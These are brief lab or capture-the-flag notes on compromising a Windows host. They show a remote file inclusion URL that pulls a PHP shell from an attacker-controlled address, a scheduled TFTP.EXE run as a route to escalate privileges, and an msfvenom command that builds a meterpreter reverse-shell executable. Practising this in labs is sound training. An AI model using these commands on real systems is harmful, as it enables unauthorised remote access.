website had rfi 

used php shell ivan - 
http://192.168.244.53:8080/site/index.php?page=http://192.168.45.245/shell.php

Looking through the C:\ root directory we have a folder called backup. Looking at the contents within and reading info.txt we see that the note mentions `TFTP.EXE` is executed every 5 minutes.

msfvenom -p windows/meterpreter/reverse_tcp lhost=10.10.14.28 lport=1111 -f exe > shell.exe
